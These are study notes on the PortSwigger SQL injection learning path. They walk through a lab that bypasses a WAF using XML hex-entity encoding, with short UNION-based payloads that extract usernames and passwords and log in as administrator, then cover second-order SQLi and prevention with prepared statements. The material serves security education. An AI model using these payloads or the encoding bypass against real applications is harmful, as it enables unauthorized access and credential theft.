>Note: A web application firewall (WAF) will block request that contain obvious signs of a SQL injection attack. You'll need to find a way to obfuscate your malicious query to bypass this filter. We recommend using the Hackvektor extension to do this.

**Screenshots:**

![Lab: SQLi filter bypass via XML encoding — not solved](images/lab-0.15-xml-filter-bypass/open-lab-0.15.png)

![Burp — capture POST /product/stock](images/lab-0.15-xml-filter-bypass/capture-xml-request-repeater-0.15.png)

![Repeater — plain SQLi blocked by WAF](images/lab-0.15-xml-filter-bypass/sql-injection-waf-blocked-0.15.png)

![Hackvertor — hex entity encoding](images/lab-0.15-xml-filter-bypass/hex-entities-encoding-0.15.png)

![Repeater — time-based test (encoded)](images/lab-0.15-xml-filter-bypass/time-based-sqli-test-0.15.png)

![Repeater — ORDER BY 1 (encoded)](images/lab-0.15-xml-filter-bypass/order-by-1-column-test-0.15.png)

![Repeater — ORDER BY 2 error](images/lab-0.15-xml-filter-bypass/order-by-2-column-error-0.15.png)

![Repeater — UNION SELECT NULL (encoded)](images/lab-0.15-xml-filter-bypass/union-select-null-test-0.15.png)

![Repeater — information_schema enumeration](images/lab-0.15-xml-filter-bypass/information-schema-table-enumeration-0.15.png)

![Repeater — discover users table](images/lab-0.15-xml-filter-bypass/users-table-discovery-0.15.png)

![Repeater — enumerate users columns](images/lab-0.15-xml-filter-bypass/users-table-column-enumeration-0.15.png)

![Repeater — extract usernames and passwords](images/lab-0.15-xml-filter-bypass/extract-usernames-passwords-0.15.png)

![Login — administrator](images/lab-0.15-xml-filter-bypass/administrator-login-0.15.png)

![Lab solved — logged in as administrator](images/lab-0.15-xml-filter-bypass/lab-solved-0.15.png)

#### Tutorial

##### Tutorial

1. Capture the `POST /product/stock` request and send it to **Repeater**.
2. Plain SQLi is blocked by the WAF (`1; select pg_sleep(10)--`).
3. Hex-encode the XML entities of the payload (Hackvertor) to bypass the filter.
4. Encoded `ORDER BY 4--` → error; `UNION SELECT NULL--` → `200`.
5. Enumerate tables/columns via `information_schema` (hex-encoded).
6. `UNION SELECT username||'~'||password FROM users--` → extract credentials.
7. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary>37. SQL Injection - Lab #17 SQL injection with filter bypass via XML encoding — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=ELdyZm0nK4g
Purpose: This lab contains a SQL injection vulnerability in its stock check feature. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables.
</details>

<details>
<summary>38. SQL injection with Filter Bypass via XML Encoding — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=2iqMm0gMyHk
Purpose: Learn about SQL Injection vulnerabilities. In this video, we are going to have a look at how to exploit an SQLi vulnerability, bypassing WAF filters via XML encoding. We'll also explore SQLMap tamper scripts and [attempt] to debug encoding issues.
</details>

</details>

## Second-order SQL injection

First-order SQL injection occurs when the application processes user input from an HTTP request and incorporates the input into a SQL query in a unsafe way.

Second-order SQL injection occurs when the application takes user input into a database, but no vulnerability occurs at the point where the data is stored. Later, when handling a different HTTP request, the application retrieves the stored data and incorporates it into a SQL query in an unsafe way. For this reason, second-order SQL injection is also known as stored SQL Injection.

Second-order SQL Injection often in situations where developers are aware of SQL injection vulnerabilities, and so safely handle the initial placement of the input into the database. When the data is later processed, it is deemend to be safe, since it was previously placed into the database safely. At this point, the data is handled in an unsafe way, because the developer wrongly deems it to be trusted.

## How to prevent SQL injection

You cant prevent instances of SQL injection using parameterized queries instead of string concatenation within the query. These parameterized queries are also known as "prepared statements".

The following code is vulnerable to SQL injection because the user input is concatenated directly into query:

```sql
String query = "SELECT * FROM products WHERE category = '"+ input + "'";
Statement statement = connection.createStatement();
ResultSet resultSet = statement.executeQuery(query);
```
You can rewrite this code in a way prevents the user input from interfering with the query structure:

```SQL
PreparedStatement statement = connection.prepareStatement("SELECT * FROM products WHERE category = ?");
statement.setString(1, input);
ResultSet resultSet = statement.executeQuery();
```

### How to prevent SQL injection - Continued

You can use parameterized queries for any situation where untrusted input appears as data within the query, including the `WHERE` clause and values in an `INSERT` or `UPDATE` statement. They can't be used to handle untrusted input in other parts of the query, such as table or column names, or the `ORDER BY` clause. Application fuctionality that places untrusted data into these parts of the query needs to take a different approach, such as:

- Whitelisting permitted input values.
- Using different logic to deliver the required behaviour.

For a parameterized query be effective in preventing SQL injection, the string that is used in the query must always be a hard-coded constant. It must never contain any variable data from any origin. Do not be tempted to decide case-by-case whether an item of data is trusted, and continue using string concatenation within the query for cases that are considered safe. It's easy to make mistakes about the possible origin of data, or for changes in other code to taint trusted data.

## Well done! You've completed SQL injection.

**SQL Injection (SQLi)**

This learning path introduces SQL Injection (SQLi), one of the most critical web security vulnerabilities. You have learned how to detect and exploit SQL Injection to uncover hidden data, manipulate application behavior, and understand essential techniques for securing applications against SQLi attacks.

[PortSwigger – SQL Injection Learning Path](https://portswigger.net/web-security/learning-paths/sql-injection)

**Status:** Completed ✓
